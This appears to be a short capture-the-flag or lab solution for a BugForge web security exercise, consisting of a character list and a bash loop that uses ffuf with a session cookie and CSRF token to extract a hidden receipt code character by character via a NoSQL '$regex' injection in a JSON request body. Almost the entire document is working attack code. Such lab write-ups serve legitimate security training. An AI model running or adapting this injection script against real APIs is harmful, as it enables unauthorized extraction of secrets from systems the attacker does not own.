## create list

```
printf '%s\n' {a..z} {0..9} > chars.txt
```

## use your session and csrf

```
URL='https://lab-****-wb0juu.labs-app.bugforge.io/api/receipts/check'
COOKIE='relaybox_session=0**********f9c792bce9cbcc43898153'
CSRF='5c3edb6cf0c7**********c54c557718dc0482527a826'
BODY='{"shipmentRef":"RB-7731-KM","code":{"$regex":"^RBX-%sFUZZ"}}'

known=''
for i in $(seq 1 6); do
  ch=$(ffuf -s -u "$URL" -X POST \
        -H "Cookie: $COOKIE" \
        -H "X-CSRF-Token: $CSRF" \
        -H 'Content-Type: application/json' \
        -d "$(printf "$BODY" "$known")" \
        -w chars.txt \
        -mr '"valid":true' \
        -rate 30 2>/dev/null | tr -d '\r\n')
  [ -z "$ch" ] && { echo "No match at position $i"; break; }
  known="$known$ch"
  echo "[+] RBX-$known"
done
echo "[=] Code: RBX-$known"
```
